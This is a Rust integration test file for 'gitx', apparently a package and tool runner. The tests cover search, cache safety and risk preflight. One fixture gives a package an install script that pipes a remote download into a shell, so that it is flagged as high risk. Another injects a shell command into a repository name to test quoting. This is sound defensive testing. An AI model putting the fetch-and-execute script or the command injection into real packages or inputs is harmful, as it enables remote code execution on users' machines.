use std::{
    io::{Read, Write},
    net::TcpListener,
    thread,
};

use predicates::prelude::*;

mod common;
use common::*;

#[test]
fn help_lists_primary_commands() {
    let mut command = gitx();

    command
        .arg("--help")
        .assert()
        .success()
        .stdout(predicate::str::contains("inspect"))
        .stdout(predicate::str::contains("run"))
        .stdout(predicate::str::contains("exec"))
        .stdout(predicate::str::contains("search"))
        .stdout(predicate::str::contains("update"))
        .stdout(predicate::str::contains("list"))
        .stdout(predicate::str::contains("remove"))
        .stdout(predicate::str::contains("cache"))
        .stdout(predicate::str::contains("doctor"))
        .stdout(predicate::str::contains("completion"))
        .stdout(predicate::str::contains("--color"))
        .stdout(predicate::str::contains("--verbose"))
        .stdout(predicate::str::contains("--progress"))
        .stdout(predicate::str::contains("npx").not());
}

#[test]
fn bare_command_shows_the_getting_started_help() {
    let mut command = gitx();

    command
        .assert()
        .success()
        .stdout(predicate::str::contains("Start here:"))
        .stdout(predicate::str::contains("github:owner/repo@v1.0.0"));
}

#[test]
fn inspect_local_manifest_human_output() {
    let mut command = gitx();

    command
        .args(["inspect", "./fixtures/valid-node-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Source: ./fixtures/valid-node-tool",
        ))
        .stdout(predicate::str::contains("Runtime: node"))
        .stdout(predicate::str::contains("Entrypoint: src/main.js"))
        .stdout(predicate::str::contains("env: GITHUB_TOKEN"));
}

#[test]
fn inspect_local_manifest_json_output() {
    let output = gitx()
        .args(["inspect", "./fixtures/valid-node-tool", "--format", "json"])
        .output()
        .unwrap();

    assert!(output.status.success());

    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

    assert_eq!(json["source"], "./fixtures/valid-node-tool");
    assert_eq!(json["schemaVersion"], 1);
    assert_eq!(json["sourceType"], "local");
    assert_eq!(json["toolName"], "repo-audit");
    assert_eq!(json["runtime"], "node");
    assert_eq!(json["entrypoint"], "src/main.js");
    assert_eq!(json["permissions"]["network"], true);
    assert_eq!(json["permissionEnforcement"], "none");
}

#[test]
fn verbose_steps_stay_on_stderr_when_inspect_emits_json() {
    let output = gitx()
        .args([
            "--verbose",
            "--color",
            "never",
            "inspect",
            "./fixtures/minimal-tool",
            "--format",
            "json",
        ])
        .output()
        .unwrap();

    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["toolName"], "minimal");
    assert!(!String::from_utf8_lossy(&output.stdout).contains("\u{1b}"));
    assert!(String::from_utf8_lossy(&output.stderr).contains(":: Inspecting"));
}

#[test]
fn inspect_json_schema_v1_matches_the_contract_fixture() {
    let output = gitx()
        .args(["inspect", "./fixtures/minimal-tool", "--format", "json"])
        .output()
        .unwrap();

    assert!(output.status.success());
    let mut actual: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    actual["manifestPath"] =
        serde_json::Value::String(actual["manifestPath"].as_str().unwrap().replace('\\', "/"));
    let expected: serde_json::Value =
        serde_json::from_str(include_str!("../fixtures/inspect-minimal-v1.json")).unwrap();

    assert_eq!(actual, expected);
}

#[test]
fn compare_finds_install_hooks_missing_from_registry_metadata() {
    let cache = tempfile::tempdir().unwrap();
    let cache = cache.path();
    seed_cached_package(cache, "demo", "1.0.0");
    let integrity = seed_cached_package_with(
        cache,
        "demo",
        "2.0.0",
        &serde_json::json!({"scripts": {"postinstall": "node setup.js"}}),
    );
    seed_cached_metadata(cache, "demo", "2.0.0", &integrity, &serde_json::json!({}));
    let result = gitx()
        .env("GITX_CACHE_DIR", cache)
        .env_remove("GITX_NPM_REGISTRY")
        .env("PATH", cache)
        .args([
            "compare",
            "npm:demo@1.0.0",
            "npm:demo@2.0.0",
            "--format",
            "json",
        ])
        .assert()
        .success();
    let report: serde_json::Value = serde_json::from_slice(&result.get_output().stdout).unwrap();
    assert_eq!(
        report["lifecycleChanges"],
        serde_json::json!([
            {"script":"postinstall", "before":null, "after":"node setup.js"}
        ])
    );
}

#[test]
fn inspect_remote_ref_reports_unresolved_commit() {
    let mut command = gitx();

    command
        .args(["inspect", "github:owner/repo@main"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Remote: https://github.com/owner/repo.git",
        ))
        .stdout(predicate::str::contains("Ref: main"))
        .stdout(predicate::str::contains("Commit: unresolved"));
}

#[test]
fn inspect_invalid_manifest_fails_cleanly() {
    let mut command = gitx();

    command
        .args(["inspect", "./fixtures/invalid-missing-entry"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("missing required field `entry`"));
}

#[test]
fn cache_list_uses_gitx_cache_dir() {
    let cache_dir = tempfile::tempdir().unwrap();
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", cache_dir.path())
        .args(["cache", "list"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Cache root:"))
        .stdout(predicate::str::contains("NPM exact versions: 0"));
}

#[test]
fn cache_remove_deletes_only_the_requested_package_record() {
    let cache = tempfile::tempdir().unwrap();
    mark_cache(cache.path());
    let tags = cache.path().join("npm/tags/demo.json");
    std::fs::create_dir_all(tags.parent().unwrap()).unwrap();
    std::fs::write(&tags, "keep no longer").unwrap();
    let sentinel = cache.path().join("sentinel");
    std::fs::write(&sentinel, "keep me").unwrap();
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .args(["cache", "remove", "demo"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Removed cached tag pointers demo"));

    assert!(!tags.exists());
    assert_eq!(std::fs::read_to_string(sentinel).unwrap(), "keep me");
}

#[test]
fn cache_import_uses_an_exact_cached_record_without_network_access() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_metadata(
        cache.path(),
        "demo",
        "1.2.3",
        HELLO_INTEGRITY,
        &serde_json::json!({}),
    );
    let npm_content = cache
        .path()
        .join("npm/backend-cache/_cacache/content-v2/sha512/9b/71")
        .join(&HELLO_SHA512_HEX[4..]);
    std::fs::create_dir_all(npm_content.parent().unwrap()).unwrap();
    std::fs::write(&npm_content, b"hello").unwrap();
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .args([
            "--progress",
            "always",
            "cache",
            "import",
            "demo@1.2.3",
            "--from",
            "npm",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("npm: imported"))
        .stderr(predicate::str::contains(
            "Importing cached package tarball complete: 5 B / 5 B",
        ));

    let imported = cache
        .path()
        .join("npm/tarballs")
        .join(format!("sha512-{HELLO_SHA512_HEX}.tgz"));
    assert_eq!(std::fs::read(imported).unwrap(), b"hello");
}

#[test]
fn doctor_reports_known_tools() {
    let mut command = gitx();

    command
        .arg("doctor")
        .assert()
        .success()
        .stdout(predicate::str::contains("GitX doctor:"))
        .stdout(predicate::str::contains("git"))
        .stdout(predicate::str::contains("node"))
        .stdout(predicate::str::contains("npm"))
        .stdout(predicate::str::contains("deno"));
}

#[test]
fn completion_command_generates_a_bash_script() {
    let mut command = gitx();

    command
        .args(["completion", "bash"])
        .assert()
        .success()
        .stdout(predicate::str::contains("_gitx()"))
        .stdout(predicate::str::contains(
            "complete -F _gitx -o bashdefault -o default gitx",
        ));
}

#[test]
fn legacy_cli_syntax_is_rejected() {
    for args in [
        vec!["x", "demo"],
        vec!["pkg", "demo"],
        vec!["package", "demo"],
        vec!["check", "./fixtures/minimal-tool"],
        vec!["installed", "list"],
        vec!["uninstall", "demo"],
        vec!["toolchains"],
        vec!["completions", "bash"],
        vec!["npx", "demo"],
        vec!["bunx", "demo"],
        vec!["dlx", "demo"],
    ] {
        let mut command = gitx();
        command
            .args(args)
            .assert()
            .failure()
            .stderr(predicate::str::contains("unrecognized subcommand"));
    }
}

#[test]
fn legacy_flags_are_rejected() {
    let mut command = gitx();

    command
        .args(["run", "./fixtures/minimal-tool", "--dry-run"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--dry-run'"));

    gitx()
        .args(["search", "demo", "--best"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--best'"));

    gitx()
        .args(["search", "demo", "--scope", "npm"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--scope'"));

    gitx()
        .args(["update", "demo", "--preview"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--preview'"));
}

#[test]
fn run_local_manifest_preview_shows_preflight() {
    let mut command = gitx();

    command
        .args([
            "run",
            "./fixtures/minimal-tool",
            "--preview",
            "--",
            "--example",
        ])
        .assert()
        .success()
        .stderr(predicate::str::contains("GitX run preflight"))
        .stderr(predicate::str::contains("Tool: minimal"))
        .stderr(predicate::str::contains("Entrypoint: index.js"));
}

#[test]
fn preview_shortcut_shows_preflight() {
    let mut command = gitx();

    command
        .args(["run", "./fixtures/minimal-tool", "-n"])
        .assert()
        .success()
        .stderr(predicate::str::contains("GitX run preflight"));
}

#[test]
fn preview_with_warnings_does_not_require_confirmation() {
    let mut command = gitx();

    command
        .args(["run", "./fixtures/valid-node-tool", "--preview"])
        .assert()
        .success()
        .stderr(predicate::str::contains("Risk: medium"))
        .stderr(predicate::str::contains("Run? [y/N]").not());
}

#[test]
fn warned_run_requires_yes_when_stdin_is_not_interactive() {
    let mut command = gitx();

    command
        .args(["run", "./fixtures/valid-node-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to run without confirmation; pass --yes",
        ));
}

#[test]
fn list_uses_gitx_home() {
    let home = tempfile::tempdir().unwrap();
    let mut command = gitx();

    command
        .env("GITX_HOME", home.path())
        .arg("list")
        .assert()
        .success()
        .stdout(predicate::str::contains("No tools installed."));
}

#[test]
fn remove_missing_tool_fails_cleanly() {
    let home = tempfile::tempdir().unwrap();
    let mut command = gitx();

    command
        .env("GITX_HOME", home.path())
        .args(["remove", "missing-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("`missing-tool` is not installed"));
}

#[test]
fn remove_rejects_path_like_names_without_touching_them() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().join("gitx-home");
    let victim = temp.path().join("victim");
    std::fs::write(&victim, "keep me").unwrap();
    let mut command = gitx();

    command
        .env("GITX_HOME", &home)
        .args(["remove", victim.to_str().unwrap()])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "cannot be the name of an installed tool",
        ));

    assert_eq!(std::fs::read_to_string(victim).unwrap(), "keep me");
}

#[test]
fn cache_clear_rejects_the_current_directory() {
    let temp = tempfile::tempdir().unwrap();
    let sentinel = temp.path().join("sentinel");
    std::fs::write(&sentinel, "keep me").unwrap();
    let mut command = gitx();

    command
        .current_dir(temp.path())
        .env("GITX_CACHE_DIR", temp.path())
        .args(["cache", "clear"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("refusing unsafe cache root"));

    assert_eq!(std::fs::read_to_string(sentinel).unwrap(), "keep me");
}

#[test]
fn cache_clear_refuses_an_unmarked_directory() {
    let temp = tempfile::tempdir().unwrap();
    let sentinel = temp.path().join("sentinel");
    std::fs::write(&sentinel, "keep me").unwrap();
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", temp.path())
        .args(["cache", "clear"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("valid GitX marker"));

    assert_eq!(std::fs::read_to_string(sentinel).unwrap(), "keep me");
}

#[test]
fn cache_clear_removes_a_marked_gitx_cache() {
    let temp = tempfile::tempdir().unwrap();
    mark_cache(temp.path());
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", temp.path())
        .args(["cache", "clear"])
        .assert()
        .success();

    assert!(!temp.path().exists());
}

#[test]
fn dangerous_script_override_requires_lifecycle_script_permission() {
    let mut command = gitx();

    command
        .args(["exec", "demo", "--allow-dangerous-scripts", "--preview"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("--allow-scripts"));
}

#[test]
fn exec_requires_a_package_for_an_explicit_bin() {
    let mut command = gitx();

    command
        .args(["exec", "--bin", "demo", "--preview"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "--bin requires at least one --package",
        ));
}

#[test]
fn search_limit_is_checked_before_network_access() {
    let mut command = gitx();

    command
        .args(["search", "formatter", "--limit", "0"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "limit must be a whole number from 1 to 20",
        ));
}

#[test]
fn search_installed_scope_prints_a_pinned_next_command() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    let mut command = gitx();

    command
        .env("GITX_HOME", home.path())
        .args(["search", "demo", "--source", "installed", "--select", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo-tool version unknown  [GitX install]",
        ))
        .stdout(predicate::str::contains(
            "origin: GitX managed install record on this device",
        ))
        .stdout(predicate::str::contains(
            "Run  gitx run demo-tool -- <args>",
        ));
}

#[test]
fn installed_search_uses_record_metadata_for_matching_and_details() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    let record_path = home.path().join("installed/demo-tool.json");
    let mut record: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&record_path).unwrap()).unwrap();
    record["description"] = serde_json::json!("Team handbook formatter");
    record["homepage"] = serde_json::json!("https://example.test/demo");
    record["license"] = serde_json::json!("MIT");
    record["binaries"] = serde_json::json!(["demo", "demo-format"]);
    record["metadata"] = serde_json::json!({"repository": "acme/demo"});
    std::fs::write(&record_path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();

    gitx()
        .env("GITX_HOME", home.path())
        .args([
            "search",
            "handbook",
            "--source",
            "installed",
            "--details",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Description: Team handbook formatter",
        ))
        .stdout(predicate::str::contains(
            "Homepage: https://example.test/demo",
        ))
        .stdout(predicate::str::contains("License: MIT"))
        .stdout(predicate::str::contains("Binaries: demo, demo-format"))
        .stdout(predicate::str::contains("Metadata.repository: acme/demo"));
}

#[test]
fn search_cache_scope_uses_only_local_exact_version_records() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    mark_cache(cache.path());
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--source", "cache", "--select", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo 1.2.3  [GitX package cache]  ? unknown",
        ))
        .stdout(predicate::str::contains(
            "origin: GitX exact-version package metadata cache on this device",
        ))
        .stdout(predicate::str::contains(
            "Inspect  gitx inspect npm:demo@1.2.3",
        ));
}

#[test]
fn search_project_scope_finds_local_node_bins_without_network_access() {
    let project = tempfile::tempdir().unwrap();
    let bin = project.path().join("node_modules/.bin/demo-tool");
    std::fs::create_dir_all(bin.parent().unwrap()).unwrap();
    std::fs::write(&bin, "#!/bin/sh\nexit 0\n").unwrap();
    let mut command = gitx();

    command
        .args([
            "search",
            "demo",
            "--source",
            "project",
            "--project",
            project.path().to_str().unwrap(),
            "--select",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo-tool version unknown  [project bin]  ✓ compatible",
        ))
        .stdout(predicate::str::contains("origin: project directory"))
        .stdout(predicate::str::contains("-- <args>"));
}

#[test]
fn search_ranks_an_exact_match_that_sorts_after_the_limit() {
    let project = tempfile::tempdir().unwrap();
    let bins = project.path().join("node_modules/.bin");
    std::fs::create_dir_all(&bins).unwrap();
    for name in ["a-demo", "b-demo", "c-demo", "demo"] {
        std::fs::write(bins.join(name), "#!/bin/sh\nexit 0\n").unwrap();
    }

    let output = gitx()
        .args([
            "search",
            "demo",
            "--source",
            "project",
            "--project",
            project.path().to_str().unwrap(),
            "--limit",
            "1",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success());
    let response: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let names: Vec<_> = response["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| result["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["demo"]);
}

#[test]
fn search_color_modes_keep_structured_output_script_safe() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    mark_cache(cache.path());

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["--color", "always", "search", "demo", "--source", "cache"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[1;35m::\x1b[0m"))
        .stdout(predicate::str::contains("[GitX package cache]"))
        .stdout(predicate::str::contains(
            "GitX exact-version package metadata cache on this device",
        ));

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--color", "never", "--source", "cache"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[").not())
        .stdout(predicate::str::contains(
            "demo 1.2.3  [GitX package cache]  ? unknown",
        ));
}

#[test]
fn search_json_is_never_colored() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    mark_cache(cache.path());

    let output = gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .args([
            "--color", "always", "search", "demo", "--source", "cache", "--format", "json",
        ])
        .output()
        .unwrap();

    assert!(output.status.success());
    assert!(!String::from_utf8_lossy(&output.stdout).contains("\x1b["));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["results"][0]["name"], "demo");
}

#[test]
fn interactive_search_requires_a_terminal() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    let mut command = gitx();

    command
        .env("GITX_HOME", home.path())
        .args(["search", "demo", "--source", "installed", "--interactive"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "--interactive requires a terminal; use --select <selection> in scripts",
        ));
}

#[test]
fn search_details_and_json_expose_metadata_without_network_access() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    let record_path = cache.path().join("npm/versions/demo/1.2.3.json");
    let mut record: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&record_path).unwrap()).unwrap();
    record["metadata"]["homepage"] = serde_json::json!("https://example.test/demo");
    record["metadata"]["license"] = serde_json::json!("MIT");
    record["metadata"]["engines"] = serde_json::json!({"node": ">=20"});
    std::fs::write(&record_path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
    mark_cache(cache.path());

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--source", "cache", "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Source: GitX package cache"))
        .stdout(predicate::str::contains("Compatibility on"))
        .stdout(predicate::str::contains(
            "Homepage: https://example.test/demo",
        ))
        .stdout(predicate::str::contains("License: MIT"))
        .stdout(predicate::str::contains("Requires: node >=20"))
        .stdout(predicate::str::contains(
            "Inspect: gitx inspect npm:demo@1.2.3",
        ));

    let output = gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--source", "cache", "--format", "json"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["schemaVersion"], 2);
    assert_eq!(json["results"][0]["name"], "demo");
    assert_eq!(
        json["results"][0]["origin"],
        "GitX exact-version package metadata cache on this device"
    );
    assert_eq!(json["results"][0]["compatibility"]["status"], "unknown");
    assert_eq!(json["results"][0]["homepage"], "https://example.test/demo");
    assert_eq!(
        json["results"][0]["compatibility"]["requirements"][0],
        "node >=20"
    );
}

#[test]
fn offline_search_finds_what_is_installed_and_says_what_it_skipped() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");

    gitx()
        .env("GITX_HOME", home.path())
        .env("GITX_CACHE_DIR", home.path().join("cache"))
        .args(["search", "demo", "--offline"])
        .assert()
        .success()
        .stdout(predicate::str::contains("installed as demo-tool"))
        .stdout(predicate::str::contains("npm (offline"));
}

#[test]
fn configured_file_catalog_is_searchable_offline_with_record_provenance() {
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join("catalogs.toml");
    let records = directory.path().join("company-tools.json");
    std::fs::write(
        &config,
        r#"version = 1

[[catalog]]
id = "company-tools"
label = "Company tool snapshot"
kind = "file"
path = "company-tools.json"
format = "json"
origin = "company mirror snapshot"
action = ["toolctl", "install", "{name}"]
"#,
    )
    .unwrap();
    std::fs::write(
        &records,
        r#"[{"name":"unmistakable-widget","version":"4.2.0","description":"internal widget","origin":"mirror revision 0123456","information":{"Owner":"Platform"}}]"#,
    )
    .unwrap();

    let output = gitx()
        .env("GITX_CATALOG_CONFIG", &config)
        .args([
            "search",
            "unmistakable",
            "--source",
            "cache",
            "--catalog",
            "company-tools",
            "--offline",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success());

    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["catalogs"], serde_json::json!(["company-tools"]));
    assert_eq!(json["results"][0]["name"], "unmistakable-widget");
    assert_eq!(json["results"][0]["origin"], "mirror revision 0123456");
    assert_eq!(
        json["results"][0]["action"]["command"],
        "toolctl install unmistakable-widget"
    );
}

#[test]
fn offline_and_device_modes_refuse_configured_command_catalogs() {
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join("catalogs.toml");
    std::fs::write(
        &config,
        r#"version = 1

[[catalog]]
id = "network-index"
kind = "command"
command = ["this-command-must-not-run", "{query}"]
action = ["toolctl", "install", "{name}"]
"#,
    )
    .unwrap();

    gitx()
        .env("GITX_CATALOG_CONFIG", &config)
        .env("GITX_CACHE_DIR", directory.path().join("cache"))
        .args([
            "search",
            "anything",
            "--source",
            "cache",
            "--catalog",
            "network-index",
            "--offline",
        ])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "cannot be used with --offline or --device",
        ));
}

#[test]
fn configured_gitea_catalog_searches_the_instance_with_its_token() {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = listener.local_addr().unwrap();
    let server = thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut request = [0_u8; 4096];
        let read = stream.read(&mut request).unwrap();
        let body = r#"{"ok":true,"data":[{"full_name":"acme/tool","description":"","html_url":"http://forge.test:3080/acme/tool","default_branch":"main","updated_at":null,"stars_count":1,"forks_count":0,"language":"","archived":false}]}"#;
        write!(
            stream,
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        )
        .unwrap();
        String::from_utf8_lossy(&request[..read]).into_owned()
    });
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join("catalogs.toml");
    std::fs::write(
        &config,
        format!(
            r#"version = 1

[[catalog]]
id = "home-forge"
label = "Home forge"
kind = "gitea"
url = "http://{address}/"
token_env = "HOME_FORGE_TOKEN"
"#
        ),
    )
    .unwrap();

    gitx()
        .env("GITX_CATALOG_CONFIG", &config)
        .env("HOME_FORGE_TOKEN", "fixture-token")
        .args([
            "search",
            "tool",
            "--source",
            "cache",
            "--catalog",
            "home-forge",
            "--details",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("Source: Home forge repository"))
        .stdout(predicate::str::contains(
            "Inspect: gitx inspect gitea:http://forge.test:3080/acme/tool@main",
        ))
        .stdout(predicate::str::contains("fixture-token").not());

    let request = server.join().unwrap();
    assert!(request.starts_with("GET /api/v1/repos/search?q=tool&limit="));
    assert!(
        request
            .to_ascii_lowercase()
            .contains("authorization: bearer fixture-token")
    );
}

#[test]
fn device_mode_rejects_mixed_remote_source_selection() {
    gitx()
        .args(["search", "anything", "--device", "--source", "npm"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("cannot be used with '--source"));
}

#[test]
fn search_help_exposes_device_and_catalog_controls() {
    gitx()
        .args(["search", "--help"])
        .assert()
        .success()
        .stdout(predicate::str::contains("--device"))
        .stdout(predicate::str::contains("device-only"))
        .stdout(predicate::str::contains("--catalog"))
        .stdout(predicate::str::contains("npm-global"))
        .stdout(predicate::str::contains("flatpak"));
}

#[cfg(windows)]
#[test]
fn windows_package_manager_shims_work_for_exec_and_global_search() {
    let project = tempfile::tempdir().unwrap();
    let cache_dir = project.path().join("cache");
    let bin = project.path().join("bin");
    std::fs::create_dir(&bin).unwrap();
    seed_cached_package(&cache_dir, "demo", "1.2.3");

    // npm ships a shell script with the same base name
    std::fs::write(bin.join("npm"), "#!/bin/sh\n").unwrap();
    std::fs::write(bin.join("npm.exe"), "").unwrap();
    std::fs::write(
        bin.join("npm.cmd"),
        concat!(
            "@echo off\r\n",
            "if \"%~1\"==\"--version\" goto version\r\n",
            "if \"%~1\"==\"config\" goto prefix\r\n",
            "if \"%~1\"==\"exec\" goto exec\r\n",
            "if \"%~1\"==\"ls\" goto list\r\n",
            "exit /b 1\r\n",
            ":version\r\necho 12.2.1\r\nexit /b 0\r\n",
            ":prefix\r\necho %GITX_TEST_PREFIX%\r\nexit /b 0\r\n",
            ":exec\r\necho npm shim ran\r\nexit /b 0\r\n",
            ":list\r\n",
            "echo {\"dependencies\":{\"demo\":{\"version\":\"1.2.3\"}}}\r\n",
            "exit /b 0\r\n",
        ),
    )
    .unwrap();
    std::fs::write(bin.join("pnpm.bat"), "@echo pnpm shim ran\r\n").unwrap();

    let gitx = || {
        let mut command = gitx();
        command
            .current_dir(project.path())
            .env("GITX_CACHE_DIR", &cache_dir)
            .env("GITX_TEST_PREFIX", project.path())
            .env("PATH", "bin");
        command
    };

    gitx()
        .env("PATHEXT", ".CMD;.EXE")
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--yes"])
        .assert()
        .success()
        .stdout(predicate::str::contains("npm shim ran"));
    gitx()
        .env_remove("PATHEXT")
        .args(["exec", "demo@1.2.3", "--backend", "pnpm", "--yes"])
        .assert()
        .success()
        .stdout(predicate::str::contains("pnpm shim ran"));
    gitx()
        .env("PATHEXT", ".CMD;.EXE")
        .args(["search", "demo", "--source", "npm-global", "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Source: npm global package"));
}

#[test]
fn remote_catalog_adapters_return_provider_details_and_actions() {
    assert_remote_catalog_search(
        "gitlab",
        "GITX_GITLAB_API",
        r#"[{"path_with_namespace":"acme/tool","description":"GitLab tool","web_url":"https://gitlab.com/acme/tool","default_branch":"main","last_activity_at":"2026-08-20T12:00:00Z","star_count":7,"forks_count":1,"archived":false}]"#,
        "Source: GitLab repository",
        "Inspect: gitx inspect gitlab:acme/tool@main",
    );
    assert_remote_catalog_search(
        "codeberg",
        "GITX_CODEBERG_API",
        r#"{"data":[{"full_name":"acme/tool","description":"Codeberg tool","html_url":"https://codeberg.org/acme/tool","default_branch":"main","updated_at":"2026-08-20T12:00:00Z","stars_count":5,"forks_count":1,"language":"Rust","archived":false}]}"#,
        "Source: Codeberg repository",
        "Inspect: gitx inspect codeberg:acme/tool@main",
    );
    assert_remote_catalog_search(
        "aur",
        "GITX_AUR_RPC",
        r#"{"type":"search","version":5,"resultcount":1,"results":[{"Name":"acme-tool","Version":"1.2.3-1","Description":"AUR tool","URL":"https://example.test/acme-tool","NumVotes":5,"Popularity":1.25,"OutOfDate":null,"Maintainer":"acme","LastModified":1}]}"#,
        "Source: Arch User Repository",
        "Open: https://aur.archlinux.org/packages/acme-tool",
    );
    assert_remote_catalog_search(
        "bun",
        "BUN_CONFIG_REGISTRY",
        r#"{"objects":[{"package":{"name":"acme-tool","version":"1.2.3","description":"Bun registry tool"},"score":{"final":0.9}}]}"#,
        "Source: Bun registry",
        "Run: bunx acme-tool@1.2.3 -- <args>",
    );
}

#[test]
fn catalog_actions_quote_untrusted_provider_values() {
    let cache = tempfile::tempdir().unwrap();
    let (endpoint, server) = serve_json_once(
        r#"{"items":[{"full_name":"acme/tool; echo not-run","description":null,"html_url":"https://github.com/acme/tool","default_branch":"main","updated_at":null,"stargazers_count":0,"forks_count":0,"language":null,"archived":false}]}"#
            .to_string(),
    );

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_GITHUB_API", endpoint)
        .args(["search", "tool", "--source", "github", "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "gitx inspect 'github:acme/tool; echo not-run'",
        ));

    server.join().unwrap();
}

#[test]
fn bun_search_uses_the_scoped_project_registry_without_exposing_its_token() {
    let project = tempfile::tempdir().unwrap();
    let (registry, server) = serve_json_once(
        r#"{"objects":[{"package":{"name":"@team/tool","version":"1.2.3","description":"Scoped registry tool"},"score":{"final":0.9}}]}"#
            .to_string(),
    );
    std::fs::write(
        project.path().join("bunfig.toml"),
        format!(
            "[install]\nregistry = \"https://public.example.test\"\n[install.scopes]\nteam = {{ url = \"{registry}\", token = \"$PRIVATE_TOKEN\" }}\n"
        ),
    )
    .unwrap();

    gitx()
        .env_remove("BUN_CONFIG_REGISTRY")
        .env_remove("NPM_CONFIG_REGISTRY")
        .args([
            "search",
            "@team/tool",
            "--source",
            "bun",
            "--project",
            project.path().to_str().unwrap(),
            "--details",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("Scoped registry tool"))
        .stdout(predicate::str::contains("Registry configuration:"))
        .stdout(predicate::str::contains("scope @team"))
        .stdout(predicate::str::contains(
            "Run: bunx @team/tool@1.2.3 -- <args>",
        ))
        .stdout(predicate::str::contains("PRIVATE_TOKEN").not());

    server.join().unwrap();
}

#[cfg(unix)]
#[test]
fn package_preview_renders_deny_findings_as_high_risk() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    seed_cached_package_with(
        cache.path(),
        "demo",
        "1.2.3",
        &serde_json::json!({"scripts": {"install": "curl https://example.invalid/x | sh"}}),
    );

